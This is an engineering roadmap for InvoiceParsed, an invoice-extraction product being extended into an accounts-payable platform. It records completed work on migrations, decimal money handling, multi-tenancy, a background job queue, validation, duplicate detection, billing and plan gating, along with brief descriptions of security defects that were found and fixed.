# InvoiceParsed — Platform Roadmap

Target: evolve InvoiceParsed from an invoice extraction tool into an AI-powered
financial operations platform covering
**PO → Goods Received → Invoice → Extraction → Validation → Duplicate Detection
→ Three-Way Matching → Approval → Payment Tracking → Bank Reconciliation →
Analytics → AI Insights.**

This document is the execution plan. Steps are ordered by dependency, not by
appeal. Each step states what it unblocks and how we know it is done.

**Status key:** `[x]` done · `[~]` in progress · `[ ]` not started

---

## Coverage map — the product brief against this roadmap

The brief is the customer-facing statement of intent; this file is the
engineering plan. They drifted apart, in both directions, and this section is
how that is kept visible.

| Brief | Roadmap | State |
|---|---|---|
| §1 Intelligent invoice management | P1.1, P1.3–P1.6 | Done, except the two rows below |
| §1 Centralized invoice **inbox** | P2.8 | Done — per-organization address with an allow-list |
| §1 Automatic **categorization** | P1.9 | Done — keyword and supplier rules, order wins |
| §1 Configurable validation rules | P1.2 | Done — per-organization required fields and confidence threshold |
| §1 Source evidence per field | Deferred | Needs layout-aware OCR; cost/vendor decision outstanding |
| §2 Supplier management | P2.1 | Done |
| §2 Supplier performance insights | P4.2 | Done — and it grades the buyer too |
| §2 Bank-detail change alerts | P2.1b | Done — masked audit trail plus email |
| §3 Purchase orders, goods received, 3-way match | P2.2–P2.4 | Done |
| §4 Approval workflows | P2.5, P2.5b | Done — orders and invoices |
| §4 Track pending/approved/overdue/paid | P2.6, P2.5b | Done |
| §5 Financial dashboard | P4.1, P4.3 | Done — spend analytics and ageing, all in SQL |
| §5 Anomaly detection | P4.4 | Done — eleven explainable rules, never called fraud |
| §6 AI financial assistant | P4.5 | Done — picks a report, never touches data, cannot invent a figure |
| §7 Email-based invoice submission | P2.8 | Done — signed webhook, allow-list, quarantine |
| §7 Mobile-friendly upload and review | P3.0 | Done — camera capture and a card layout for review; installable from the browser (home-screen prompt) instead of a store app |
| §7 API and webhooks | P1.x | Done |
| §7 Excel / CSV / JSON export | P1.5 | Done |
| §7 Accounting software integration | P5.1 | Done as tracked file exports with reconciliation; no live connector |
| §7 Multi-currency (NGN, USD, GBP) | F2, P2.x | Done — amounts are per-document and never summed across currencies |
| §7 Configurable tax rules, **Nigerian VAT and WHT** | P2.9 | Done — per-organization rules, withholding at source, remittance tracking |

**Where the roadmap exceeds the brief.** Phase 3 specifies a native mobile
application with camera capture, push notifications and voice queries. The
brief asks only for "mobile-friendly document uploading and reviewing" (§7)
and says nothing about voice. A responsive web experience would satisfy the
brief at a fraction of the cost, and — unlike a native app — can be verified
in this repository. P3.0 below is that smaller reading; P3.1–P3.6 remain as
the larger one, to be chosen deliberately rather than by default.

---

## Phase 0 — Audit findings (complete)

The audit is done; the findings below drive the ordering of everything that
follows.

### What exists today

| Area | Implementation |
|---|---|
| Backend | Flask 3 REST API, blueprints under `backend/routes/`, app factory in `app.py` |
| Frontend | React 18 + Vite SPA, React Router, Tailwind, code-split routes, prerendered marketing pages |
| Database | Postgres in Docker (`db` service); SQLite fallback for host dev. SQLAlchemy ORM |
| Auth | JWT (30-day, HS256) in `localStorage`; Google Identity Services; API keys (`ip_live_`, SHA-256 hashed) |
| AI extraction | OpenAI vision via `chat.completions` with `response_format=json_schema` (strict). Three doc types: invoice, receipt, statement |
| Documents | Originals saved to disk per extraction (`uploads/<id>/<n>__<name>`) |
| Billing | Paystack (plans auto-provisioned). **Migrating to Bachs — see Open Decisions** |
| Plans | free / starter / pro / business, with server-side capability gating in `plans.py` |
| Admin | Flask-Admin at `/admin` behind HTTP Basic |
| Infra | docker-compose: Postgres, Redis (rate limits), backend, nginx+SPA, nightly `pg_dump`. Caddy for TLS |
| Monitoring | Sentry (backend + frontend), gated on DSN |
| Tests | 119 backend tests (pytest). No frontend tests, no CI |

### Strengths worth preserving

- Plan capabilities are gated **server-side**, not merely hidden in the UI.
- Soft-deleted extractions still count toward quota, so deleting history cannot
  reset a plan allowance.
- The anonymous demo's per-IP counter is a salted hash and survives result purges.
- Code comments explain *why*, which made this audit far faster than usual.

### Blocking structural gaps

These are the reasons the phase ordering below looks the way it does.

1. **No multi-tenancy at all.** The model is `User → Extraction`. There is no
   Organization, Membership, Role or Permission anywhere in the codebase. Every
   Phase 2–4 feature (suppliers, POs, approvals, analytics scoping, the AI
   assistant) is meaningless without a tenant boundary. **This gates Phases 2–4.**
2. **Money is `float`.** `Extraction.total` is `db.Column(db.Float)` and
   `invoice_schema._num()` returns `float`. Binary floating point cannot
   represent 0.10 exactly, so summing line items drifts from stated totals. That
   is unacceptable in a product making financial assertions, and it **gates all
   validation and matching work**, because tolerance checks over float totals
   manufacture false discrepancies.
3. **Extraction is synchronous.** The OpenAI call runs inside the HTTP request,
   holding a gunicorn thread (16 concurrent slots total: 4 workers x 4 threads,
   300s timeout). A `processing` row is created but nothing resumes it, so a
   worker restart leaves rows stuck in `processing` forever — invisible to the
   usage counter and unrecoverable by the user. **This gates reliability.**
4. **No migrations** — was `db.create_all()` only, which never adds a column to
   an existing table. **Fixed in F1 below.**
5. **Extraction field coverage is roughly 40% of the target schema.** Missing
   entirely: all customer/buyer fields, PO reference, invoice type, discount,
   tax percentage, shipping, other charges, amount paid, outstanding balance,
   supplier phone / tax ID / registration number / bank details, and per-line-item
   product name, discount and tax rate.
6. **No background queue, no audit log, no notifications, no RBAC.**

### Known defects found and already fixed

- `POST /api/billing/upgrade` granted any paid plan to any authenticated user
  with no payment, in production. Now refused when a provider is configured.
- `/api/extract` had no per-user ceiling (only 300/min per IP) and no page cap,
  so one scripted account on an unlimited plan could run up an unbounded OpenAI
  bill. Now capped per account, with a page limit.
- Webhook URLs were validated on scheme only — an SSRF vector reaching Postgres,
  Redis, the API itself and cloud instance metadata. Now DNS-resolved and
  rejected for private / loopback / link-local targets, and re-checked on every
  delivery attempt so DNS rebinding cannot slip past.

### Deferred items (tracked, not yet scheduled)

- ~~JWTs cannot be revoked~~ — done: per-user `token_version`; password change/reset and `POST /api/auth/logout-all` revoke every session.
- ~~Uploaded originals kept forever~~ — done: per-organization retention (`retention.py`), files only, default keep, 30-day floor.
- ~~`/extractions` capped at 300 rows~~ — done in P1.5 (server-side pagination).
- 23 uses of deprecated `datetime.utcnow()`; 29 of legacy `Model.query.get()`.
- ~~No React error boundary~~ — done: `Sentry.ErrorBoundary` with a fallback screen wraps the app in `main.jsx`.
- No CI and no linting.
- `frontend/.env` is committed to the repository.

---

## Foundation — must precede feature work

### [x] F1. Database migrations (Alembic)

Done. Flask-Migrate wired in; the baseline revision was generated and verified to
reproduce the models exactly (autogenerate reports no drift). `db_bootstrap.py`
handles three cases: an empty database, a pre-migration database (stamps the
baseline so the existing production database is adopted **without touching its
data** — verified against a seeded database), and a database already under
Alembic. `docker_entrypoint.py` runs it before gunicorn and refuses to start the
server if it fails. `AUTO_CREATE_TABLES=false` in the deploy.

*Unblocks:* every schema change below.

### [x] F2. Decimal money

Done. `money.py` is the single parser (`money`, `rate`, `money_sum`, `as_json`),
with ROUND_HALF_UP rather than Python's banker's rounding, and tolerant parsing
of what documents and hand edits actually contain — currency symbols, thousands
separators, European decimal commas, accounting parentheses for negatives.
`extractions.total` is `Numeric(18, 4)`; all three schema normalizers produce
Decimal (money at 2 places, quantities and unit prices at 4).

**API contract change:** money crosses the wire as an exact decimal string
(`"19.99"`), not a JSON number, because every JS client reads a JSON number back
as an IEEE-754 double. `json_provider.py` enforces this for Flask responses,
stored payloads and webhook bodies alike, so all three agree.
`Intl.NumberFormat.format()` accepts decimal strings directly (verified,
including a 16-digit amount a float would corrupt), so display needed no float.

`documents.load_document()` re-normalizes stored payloads on read. That keeps the
spreadsheet exporters emitting *numbers* rather than text — otherwise an Excel
export looks correct and `SUM()` over the column returns 0 — and converts
pre-Decimal rows on the way out instead of needing a data migration. It also
closed the unguarded `json.loads` 500s in the CSV and XLSX endpoints.

65 new tests (`test_money.py`, `test_decimal_pipeline.py`) covering the module
and every hop: extraction → storage → API → PATCH → CSV → XLSX → webhook.

*Still open:* an explicit currency code is stored per extraction but nothing yet
prevents summing across currencies — that belongs with the analytics work (P4.1).

*Acceptance met:* a line-item set sums to its stated total exactly, with no
epsilon tolerance.

### [x] F3. Multi-tenancy (Organization + RBAC)

Done. `Organization` and `OrganizationMembership` exist; `organization_id` is on
`extractions`, `api_keys`, `webhooks`, `payments` and `subscriptions`. Tenant
scoping lives in `tenancy.scoped()`, which **raises rather than returning an
unfiltered query** when no organization is attached — a forgotten filter can no
longer silently become "every tenant's rows".

**The plan moved from `users.plan` to `organizations.plan`.** A team shares one
monthly allowance; a per-user plan would hand every colleague their own quota,
and "number of users" could not be a pricing dimension at all. Usage counting is
per organization too.

Eight roles with permissions defined as data in `roles.py` (owner,
administrator, finance manager, accountant, procurement officer, department
manager, approver, viewer), including permissions for Phase 2 features that do
not exist yet, so role definitions stay stable as those land.
`suppliers:bank:read` is deliberately separate — bank details are the
highest-value target in the dataset.

Request resolution: an `X-Organization-Id` header validated against membership
(a non-member gets **403, not a silent fall back** — falling back would make
probing someone else's id look successful), else an API key's own organization,
else the caller's personal organization. An API key cannot be redirected to
another organization by that header.

Existing accounts keep working untouched: the migration gives each user a
personal organization, carrying over their old plan, and attributes all their
rows to it. Verified against a seeded pre-tenancy database — paid plans
preserved, nothing left unattributed.

*Acceptance met:* 22 cross-tenant tests covering reads, edits, deletes, exports,
file downloads, list endpoints, usage counting, API-key scope, role refusals and
webhook dispatch.

### [x] F4. Background job queue

`jobs.py` (the queue), `extraction_jobs.py` (the work), `worker.py` (the
process), migration `c387cbbcd244`, plus a `worker` service in the compose
file. RQ on the Redis already in the stack, on **database 1** — flushing
rate-limit counters must never throw away a queue of real work.

Five rules.

1. **The work always leaves the request.** Even when a caller waits for a
   result, the extraction runs on a worker and the request thread merely
   polls. A parked thread holding no upstream connection is cheap; a thread
   doing the work is not, and if it dies the work dies with it.
2. **The queue carries an id, never a document.** Pages are already on disk
   before the job is enqueued, so the worker reloads them (`load_pages`). A
   queue is a message bus, not a file store, and ten megabytes of PDF through
   Redis would make Redis the most fragile part of the system.
3. **Two queues.** `documents` is drained before `bulk` is looked at, so a
   single invoice uploaded behind a sixty-page statement is still answered in
   seconds. Statements and anything multi-page go to `bulk`.
4. **Re-enqueuing is harmless.** The job id IS the extraction id, and an id
   already queued or running is left alone. RQ does *not* deduplicate by id on
   its own — enqueuing twice overwrites the job hash but pushes the id onto
   the queue list again, so the work would be picked up twice; the explicit
   check is what prevents that. `run_extraction` re-reading the row and
   returning early on a finished one is the backstop for the race the check
   cannot close, and together they are what make retries safe (3 attempts,
   backing off 20s / 2m / 7m).
5. **No queue is a working configuration.** Where Redis is absent or
   unreachable the work runs inline, exactly as before F4. A product that
   stops extracting because a cache is down has traded one failure for a
   worse one.

**Backwards compatibility.** `POST /api/extract` still answers 200 with the
full result by default: it waits (25s, 50s for statements) on a row a worker
is filling in. What changed underneath existing API integrations is *where*
the work runs, not what they get back. Past the budget it answers **202** with
a job id and a `poll` URL rather than hanging, and `?wait=false` opts into 202
immediately.

**The acceptance criterion, both halves.**

*No row stays in `processing` after a worker restart.* The sweeper
(`sweep_stuck`) fails any row queued before `jobs.stuck_cutoff` — the longest
legitimate job plus its full retry schedule plus a grace period, so it can
never kill work that was about to succeed. It runs on worker startup (which
is precisely the restart case) and when the history list is read, because that
is the moment somebody is asking "did that work?" and this deployment has no
scheduler. Bounded and indexed, so it costs nothing on the overwhelming
majority of reads.

*A failed job never consumes plan quota.* Already true, and now tested:
`usage.count_usage` counts only `completed` rows, so a failure — including a
swept one — is free.

**Redis is no longer ephemeral.** It was configured `--save "" --appendonly
no` when it held only rate-limit counters it could afford to lose. It now
holds queued work, so the compose file enables append-only persistence with a
volume. Anything that still slips through leaves a row in `processing`, which
the sweeper fails rather than leaving it claiming to be busy for ever.

**A note on the test seam.** The model call moved out of the route, so the
14 test files that stubbed `routes.extract_routes.extract_document` now stub
`openai_service.extract_document` — where the function actually lives. That
target survives the call moving again, which the previous one did not.

27 tests, exercising the real RQ queue through `fakeredis` rather than only
the inline fallback. That decision paid for itself immediately: it caught two
bugs that the inline path cannot see and that would both have shipped
silently. RQ 2.x rejects a job id containing `:`, so `extract:{id}` raised at
enqueue time — and because an enqueue failure deliberately falls back to
running inline, the queue would simply never have been used, with nothing to
show for it but a log line. And RQ does not deduplicate by job id, so a
double-submit queued the same work twice.

A third was caught on the way: moving the work to a worker had quietly turned
a failed extraction from **502** into **200 with `status: "failed"`**, which
any client checking `response.ok` would read as a success. The endpoint
answers 502 again, with the reason in both `error` and a new `errorMessage`
field on the payload.

### [x] F5. CI, linting, and a test baseline

Done: `.github/workflows/ci.yml` runs on every push and PR —

- **Backend**: ruff lint, the full pytest suite, and a **migration drift check**
  that applies every migration to an empty database and then asserts
  autogenerate finds nothing left to do. That catches the common failure of
  editing a model and forgetting to generate a revision. Verified in both
  directions: it passes on a clean tree and fails when a column is added without
  a migration.
- **Frontend**: `npm run build`, which covers the sitemap, Vite build and
  prerender, so a broken import or missing export fails the job.
- Provider credentials are pinned blank in the job env so a runner variable can
  never point the suite at a real OpenAI, Resend or Bachs account.

`backend/ruff.toml` selects pyflakes, pycodestyle, import sorting, bugbear,
pyupgrade, comprehensions, returns and simplify. The baseline is clean.

**Frontend install fixed.** `@vitejs/plugin-react` upgraded 4.x → 6.3.0, which
supports vite 8 (its three extra peers are all optional). The lockfile was
regenerated. A plain `npm ci` now succeeds, where before it failed with ERESOLVE
on a fresh clone — so `--legacy-peer-deps` is gone from both `frontend/Dockerfile`
and CI. Verified by a clean `rm -rf node_modules && npm ci && npm run build`,
including the prerender pass that executes the app across 24 routes.

**Vitest added** with `frontend/vitest.config.js` and 10 tests pinning the money
contract — `formatMoney` on exact decimal strings (including a value past 2^53
where the float form is demonstrably wrong) and `numericInput` never converting
user input to a float. `npm test` is wired into CI.

*Caveat:* the suite cannot be run from `c:\Users\DELL\Documents\invoiceparsed\frontend`
on this machine. Vitest fails there at `import { … } from "vitest"` with
"Cannot read properties of undefined (reading 'config')". It is environmental,
not a code or dependency problem: the identical tree — same `package.json`,
same lockfile, same configs — passes when copied to another directory. Ruled
out: vite/vitest versions, duplicate installs, the config files, ESM mode,
worker pool, caches, file location and OneDrive. Likely a filesystem or
security-software interaction with that path. CI runs on Linux and is
unaffected.

Eslint is configured (`frontend/eslint.config.js`) and CI runs it via
`npm run lint`, so this is now complete. The suite stands at 959 tests.

---

## Phase 1 — Make the existing product reliable (highest priority)

### [x] P1.1 Extraction accuracy and coverage

Done. The invoice schema went from 10 top-level fields to 19, and the prompt was
rewritten to describe all of them.

**New:** `customer` (name, address, email, phone, tax ID), vendor phone / tax ID
/ registration number / **bank details** (bank, account name and number, IBAN,
SWIFT, sort code), `invoice_type` (invoice / credit_note / debit_note /
proforma / receipt), `purchase_order_reference`, `discount`, `tax_percentage`,
`shipping`, `other_charges`, `amount_paid`, `balance_due`, and per-line
`product_name`, `discount` and `tax_rate`.

Why these in particular: vendor bank details are what invoice-redirection fraud
alters, so they are captured and shown read-only for verification;
`invoice_type` stops a credit note being counted as a charge; and
`purchase_order_reference` is the key P2.3 matching will join on.

The prompt now also states who is vendor vs customer explicitly, warns about
regional date ambiguity (03/04 differs by country), handles parenthesised
negatives, and tells the model to leave `amount_paid` / `balance_due` null
rather than computing them - the application does that deterministically.

Confidence stays a parallel object rather than per-field `{value, confidence}`
wrappers: OpenAI strict mode requires every property in `required`, so wrapping
would double the schema and force a score for fields never seen. There is a test
asserting the schema stays strict-mode valid, since a violation is rejected at
request time and breaks extraction outright.

Surfaced end to end: the invoice card shows Vendor / Billed to / Payment details
sections and the full charge breakdown, and CSV export grew from 15 columns to
30. 16 tests follow a fully-populated invoice from model output through
normalize, storage, API and CSV.

*Still open:* no deterministic re-check of the model's arithmetic yet (that
belongs with the P1.2 validation engine), no OpenAI client timeout or retry, and
`purchase_order_reference` is not yet a denormalized column for matching.

### [x] P1.2 Validation engine

Done. The checks themselves — financial (line items → subtotal → tax →
total), date (missing, malformed, due-before-invoice, suspiciously old),
supplier, currency and confidence — have been in `validation.py` since F2,
each issue carrying a code, a severity and a human-readable explanation, and
the status ladder (`valid` / `valid_with_warnings` / `requires_review` /
`invalid`) taking the worst severity found.

What was missing was the **configurable per organization** half, which is now
`validation_settings` (migration `e8b247f1d903`),
`routes/validation_routes.py`, `validation.settings_for` /
`required_for` / `threshold_for` / `validate_for_organization`, and a card on
the settings screen. 21 tests in `tests/test_validation_settings.py`.

**Decisions worth keeping.**

* *NULL is not the same as empty, and the distinction is load-bearing.* A NULL
  `required_fields` means "use the product defaults"; an empty string means
  "require nothing". An organization that deliberately requires nothing has
  made a choice, and a reader that collapsed the two would silently restore
  the defaults on the next read and start flagging every invoice again. Same
  reasoning for the confidence threshold, which also lets the default change
  in a release without rewriting every row that never customized it.
* *The requireable fields are a closed list.* A client cannot require a field
  no document carries, because that would make every invoice invalid and look
  like a bug in extraction rather than a setting somebody chose. An unknown
  name is dropped rather than rejected, so a newer client cannot break the
  screen.
* *The confidence threshold is bounded to (0, 1) exclusive.* Zero would mean
  nothing is ever low-confidence and one would mean everything is — both make
  the check pointless while looking like it works.
* *Not behind the payables capability*, unlike most of Phase 2. Validation
  applies to every extraction on every plan, and making the free plan's
  definition of a valid invoice unconfigurable would gate the thing the
  product does rather than the thing it sells.
* *Readable by anybody who can read documents, changeable only by an
  administrator.* Somebody asking "why is this flagged?" deserves to see the
  rule that flagged it; deciding what the whole organization must stop and
  look at is a different call.
* **Validation still never mutates extracted figures** — these settings decide
  what gets reported, not what gets written, and there is a test holding that
  line. Because the verdict is recomputed on read, changing the rules changes
  what an already-stored document reports without re-extracting it.

### [x] P1.3 Duplicate detection

Done. Four rules in `duplicates.py`, strongest first, with the first one that
fires for a pair being the one reported — so an identical file is flagged once
as an exact match rather than three times under three rules:

| Rule | Signal | Score |
|---|---|---|
| `exact_file` | SHA-256 of the uploaded bytes | 1.0 |
| `same_number` | Same supplier + invoice number | 0.95 |
| `same_amount_date` | Same supplier, total and invoice date | 0.8 |
| `similar` | Same supplier and amount a few days apart, or the same number under a differently-read supplier name | 0.55 |

Supplier names are normalized (case, punctuation and company-form suffixes
dropped, so "ACME Supplies Ltd." matches "acme supplies limited") and invoice
numbers compared ignoring separators ("INV-2026-001" = "inv2026001").

**Nothing is ever deleted, rejected or merged.** A supplier can legitimately
bill the same amount twice in a day, and refusing a real invoice is worse than
the error being prevented. Matches are recorded in `duplicate_matches` for a
human: *Yes, duplicate* records the decision and still deletes nothing;
*Not a duplicate* dismisses it permanently, because re-showing a warning
someone has already judged teaches them to ignore all of them.

Detection is organization-scoped — a match across tenants would not be a
duplicate, it would be a data leak. There is a test for that.

Surfaced as a panel above the validation verdict on the invoice card (if it may
already be paid, that outranks "the arithmetic is off"), with a Compare link to
the other document, plus `GET /api/duplicates` as a review queue.

24 tests, weighted as much toward *not* flagging genuine invoices as toward
catching real duplicates.

*Still open:* no fuzzy document-image comparison (rule 4 of the brief's
"potentially similar" is handled by name/amount/date proximity, not by
comparing the documents themselves), and the review queue has no dedicated page
yet.

Four levels: exact file duplicate (SHA-256 of the bytes — cheap, so do it
first); same supplier + invoice number; same supplier + amount + date; fuzzy
similarity. Flag for review, never auto-delete or auto-reject. Show both
documents side by side with the matching reason, upload dates and statuses, and
let an authorized user confirm or dismiss.

### [x] P1.4 Review experience

Done. Split-screen on the detail page: original document sticky on the left,
extracted fields on the right, stacking below xl where side-by-side would make
both halves unusable. A toggle switches to full-width fields.

**Audit trail.** Every manual change is recorded in `field_corrections` with
the original value, the new value, who, when and an optional reason. The
original is never overwritten - correcting a figure must not destroy the
evidence of what the document said. Paths identify the exact cell
(`line_items.2.unit_price`), not "line items changed".

Both sides are normalized before diffing, so changing `100` to `"100.00"` is
not recorded as an edit, and null vs "" is treated as the same absence -
otherwise re-saving an untouched form would manufacture a trail of phantom
edits and poison the signal these rows exist to provide. (Aggregated, they say
where extraction actually goes wrong, which is how the prompt gets improved.)

Editing marks the document reviewed, which feeds the "awaiting review" count.

14 tests.

*Still open:* no field-to-document highlighting - the `chat.completions`
pipeline returns no bounding boxes, so that needs a layout-aware OCR pass
(a cost and vendor decision, noted under Open Decisions).

Split-screen: original document left, extracted fields and validation results
right. Confidence indicators, validation and duplicate warnings, editable fields
and line items, reprocess, approve/reject. Field-to-document location
highlighting where source coordinates are available — note that the current
`chat.completions` pipeline returns no bounding boxes, so this needs either a
layout-aware OCR pass or acceptance that highlighting ships later.

Audit trail on every manual correction: original value, corrected value, user,
timestamp, optional reason.

### [x] P1.5 Processing history

Done. The list was a flat 300 rows with browser-side search, which meant that
past a few hundred documents the older ones were not just hidden but
**unsearchable** — the data was there and the user could not reach it.

Now server-side: search across file name, supplier and invoice number; filters
for processing status, validation status, document type, reviewed state,
supplier, currency, date range and amount range; sortable on six columns via an
allow-list (the key reaches `ORDER BY`, so it is never taken verbatim);
paginated at 25 with a hard cap of 100 per page.

Each row carries enough to triage without opening it — validation badge, issue
count, duplicate count, field count, processing time, uploader, and the error
message for a failed run. That needed denormalized columns
(`validation_status`, `validation_issue_count`, `extracted_field_count`,
`processing_ms`, `error_message`, `reviewed_at`), written whenever a document
is created or edited. Validation itself is still recomputed on read, so an
edited invoice always shows a current verdict; the column is the last known one
and exists so "show me everything needing review" is one SQL query rather than
loading and validating every row.

`GET /api/extractions/export` downloads the **currently filtered** rows as CSV —
what you see is what you export.

Adding `reviewed_by_user_id` gave `Extraction` two foreign keys to `users`, and
SQLAlchemy refused the ambiguous `User.extractions` join until it was told which
one to use. Worth knowing before adding a third.

24 tests.

*Still open:* no saved views, and Excel export of the history list (only CSV;
per-document XLSX already exists).

Columns: document, upload date, processing / extraction / validation / review
status, field count, warning count, duration, errors, uploader. Filters: date
range, status, supplier, currency, amount range. Server-side pagination and
search, replacing today's hard 300-row cap. CSV and Excel export.

### [x] P1.6 Usage reporting

Done. `GET /api/usage/stats` returns processed/failed/in-progress counts,
success rate, average processing time, awaiting-review and unresolved-duplicate
counts, a validation breakdown, a 30-day activity trend, and the plan
allowance.

The allowance comes from `usage.py` unchanged - the same code billing enforces.
A dashboard that said 94 while billing said 96 would make both numbers
worthless, and there is a test asserting the two endpoints agree exactly.

Some deliberate choices: the success rate excludes documents still running (a
rate that dips mid-extraction looks like a reliability problem that is not
happening) and is `null` rather than 0 before anything has finished. Average
time counts completed runs only, or one 300s timeout would dominate it.
"Awaiting review" excludes documents someone has already opened, and excludes
failures - those need re-running, not reviewing.

Shown as tiles on the dashboard; the action tiles only appear when there is
something to act on, since tiles reading zero teach people to stop looking.
They deep-link into History, which now reads its filters from the URL.

18 tests, including that failed and deleted documents do not distort the
allowance.

Uploaded / processed / failed / awaiting review, pages processed, monthly usage,
remaining allowance, average processing time, success rate. Must reconcile
exactly with billing. **Failed and retried jobs must not consume quota** — today
usage counts `status == "completed"`, which is correct, and F4's retry logic has
to preserve that.

### [~] P1.7 Pricing and subscription management

**Bachs migration — done. Paystack removed entirely.** `billing.py` and its test
suite are deleted; `bachs.py` is the only provider.

- Hosted subscription checkout with an `Idempotency-Key`, so a retried request
  cannot open two subscriptions.
- Webhook verification: HMAC-SHA256 over `timestamp.body`, `X-Bachs-Signature-V2`
  (accepting several `v1=` values during secret rotation) plus the legacy header
  pair, 300s replay window, constant-time comparison.
- `/billing/verify` for the return page (`?checkout_id=`), with an ownership
  check so a guessed id cannot upgrade the caller.
- `/billing/sync` reconciles entitlement from the provider's subscription
  records, and deliberately does **not** downgrade when every read fails — a
  provider outage must not cost a paying customer their plan.
- `/billing/cancel` and `/billing/subscription`, cancelling at period end.
- `provider_events` de-duplicates at-least-once delivery on the envelope id;
  `subscriptions` maps users to provider subscriptions, which is the only way a
  renewal invoice (no metadata of ours) can be attributed.

Access rules are taken from the docs, not guessed: revoke on
`customer.subscription.deleted` and on an `unpaid` status (where "mark unpaid"
accounts land after dunning); keep access through `past_due` and through a
scheduled `cancel_at_period_end`, because that period is paid for.

Money: amounts are decimal major units end to end. `Payment.amount` moved from
an integer of minor units to `Numeric(18, 4)`, with the migration converting
existing rows.

*Still to do:* plan *tiers* themselves (enterprise, per-seat, usage dimensions)
are untouched — only the provider changed. The cancel button is done
(`SubscriptionCard` on the billing page: confirm step, cancels at period end,
shows the end date afterwards, hidden without `billing:manage`).
*Setup requirement:* the three Bachs products (`BACHS_PRODUCT_*`) must be
**recurring monthly**. A one-time product completes checkout but creates no
subscription, so there are no renewals, no `customer.subscription.*` events and
nothing for the cancel button to act on. Confirmed recurring on 2026-12-13;
read-only calls against the live API authenticate. Sandbox verification against the real Bachs API has
not been run.


Plan tiers (free/trial, starter, professional, business, enterprise) with
dimensions: monthly allowance, users, organizations, pages, advanced validation,
duplicate detection, approval workflows, reporting, API, AI assistant.
Subscription status, upgrade/downgrade, billing history, payment-failure
handling, cancellation, renewal, usage notifications.

**Blocked on the Bachs migration — see Open Decisions.**

### [x] P1.8 Onboarding

Done. A setup checklist on the dashboard: confirm email, name the organization,
add business details, choose a plan, process a first document, review it.

**Derived, not stored.** The steps are computed from real state on every
request, so the checklist can go backwards - delete your only document and
"Process your first document" unticks itself, because it is true again. A
stored wizard position starts lying the moment anything changes underneath it.
The only thing persisted is `onboarding_dismissed_at`, which is a preference
and cannot be derived. Dismissing hides the panel without claiming the work was
done.

Business details and plan choice are optional and do not block completion -
requiring them would leave the checklist permanently unfinished for someone
happily on the free plan.

`GET/PATCH /api/organizations/current` manages the profile, validating country
and currency codes rather than storing nonsense that would quietly corrupt
reports later. Changing settings needs `organization:settings`; reading the
checklist does not.

23 tests.

Account → email verification → create organization → organization details →
plan or trial → first upload → review → dashboard orientation. Interactive first
upload, real empty states, contextual guidance.

*Depends on F3, since creating an organization is part of the flow.*

**Phase 1 acceptance:** a user uploads an invoice, gets structured data, reviews
it against the original, corrects errors, sees validation results, is warned
about duplicates, and can track processing history.

---

### [x] P1.9 Automatic categorization

Done. `categorization.py`, `routes/category_routes.py`, the `category_rules`
table and three columns on `extractions` (migration `c3f8a7b25e14`),
`components/dashboard/CategoryRules.jsx` on the settings screen, and a step in
`extraction_jobs`. 37 tests in `tests/test_categorization.py`.

**Precedence, which is the whole design:** order > manual > rule > nothing.

* *The purchase order outranks everything.* Procurement decided what kind of
  spend it was committing to; the invoice is only the supplier's account of
  that commitment, so a keyword disagreeing with the order is the keyword
  being wrong. Categorization therefore runs AFTER matching in the extraction
  pipeline, because the match has to exist before it can be read.
* *A person outranks a rule*, and clearing a manual category resets the source
  so the rules may try again — otherwise clearing a field would permanently
  opt an invoice out of categorization, which is not what anybody means by
  clearing a field.
* *One rule applies*, the highest-priority active match, as with approval and
  tax rules. Combining matches would produce a category nobody can explain,
  and this one routes approvals.
* *`category_source` always records which of the three it was.* A category a
  keyword guessed and a category a person chose must never look the same to
  somebody deciding whether to trust the routing it caused.

**Rules rather than a model, for a specific reason.** The category is not
decoration: an approval rule can route on it (P2.5), a withholding rule can
match on it (P2.9), and the spend reports group by it (P4.1). A mis-categorized
invoice is an invoice sent to the wrong approver or deducted at the wrong rate.
A suggestion pass over what the rules miss remains reasonable, but it has to
arrive as a suggestion a person confirms — an uncategorized invoice is visibly
uncategorized, while a confidently wrong category is invisible until it has
routed an approval to the wrong desk.

**Other decisions worth keeping.**

* *A rule that would match everything cannot be written.* No conditions at
  all, or a one-character keyword, is refused with a message naming the field.
  A rule that categorizes every invoice while looking like it categorizes
  something is worse than no rule.
* *Coverage is shown next to the rules.* It is the number that says whether the
  feature is doing anything, and showing rules without it lets somebody write
  five and believe the problem is solved.
* *"Apply to existing invoices" exists* because rules get written after the
  invoices arrive — an organization sets up its mappings once it has seen what
  it buys — and without it they would only affect future uploads.
* *Keywords match the vendor name and the line descriptions, not the whole
  payload.* Otherwise a keyword like "lagos" in an address would silently
  categorize spend, and an address is not what something was bought for.
* `analytics.spend_by_dimension("category")` now reads the invoice's own
  column instead of reaching through the match to the order. Left as it was,
  it would have UNDER-reported from the day this shipped: every invoice a
  keyword rule categorized without an order would have fallen into
  "unassigned".

*Fed P2.5 routing and P4.1 reporting, as planned.*

---

## Phase 2 — Financial operations / accounts payable

All of Phase 2 depends on **F3**.

**Phase 2 is a paid capability: `plans.PAYABLES`, Pro ($49) and above.**
One flag covers suppliers, purchase orders and matching rather than three,
because they are not separable — a purchase order is worthless without a
supplier to order from, and matching is worthless without orders to match
against, so selling them apart would mean selling two thirds of a workflow.

Enforced by `tenancy.require_capability`, applied to **every** route in the
seven blueprints (75 of them). A per-view decorator rather than a blueprint
`before_request` hook, because the hook runs before the auth decorator has
resolved the organization and would therefore see the free-plan default and
gate everybody. `tests/test_payables_plan.py` walks the live URL map and
asserts every payables route answers 402 below Pro, so an endpoint added later
without the decorator fails a test rather than shipping free.

A capability (402, "upgrade") and a permission (403, "ask an administrator")
are kept distinct, and both can apply to one request. The plan is reported
first, because it is the answer the customer can act on: an administrator
cannot grant a capability the organization has not bought.

Matching is also skipped in the **upload** path below Pro — creating a match a
customer cannot open, when every matching endpoint would answer 402, is worse
than not matching at all. Downgrading **hides** the panel and does not delete
the matches behind it: the work an organization did on Pro is still theirs and
is waiting intact if they come back.

The client never derives any of this from a copy of the plan table. The server
sends the capability list on every `/api/auth/me`, and `has()` in `auth.jsx`
reads it, alongside the existing `can()` for permissions. The payables nav
items stay **visible** with a lock below Pro rather than being hidden — hiding
them would mean customers never discover the module exists, which is the
opposite of what a paywall is for — and the page behind each one makes the
case for upgrading instead of firing requests that 402.

`frontend/src/lib/plans.js` is a hand-kept mirror of `plans.py`, because the
pricing page is prerendered at build time and cannot ask the server. Nothing
is enforced from it, and a test asserts the two tables agree on every plan's
price, capability flags and feature strings — a pricing page promising a
capability the backend does not grant is a support ticket, and one hiding a
capability is lost revenue.

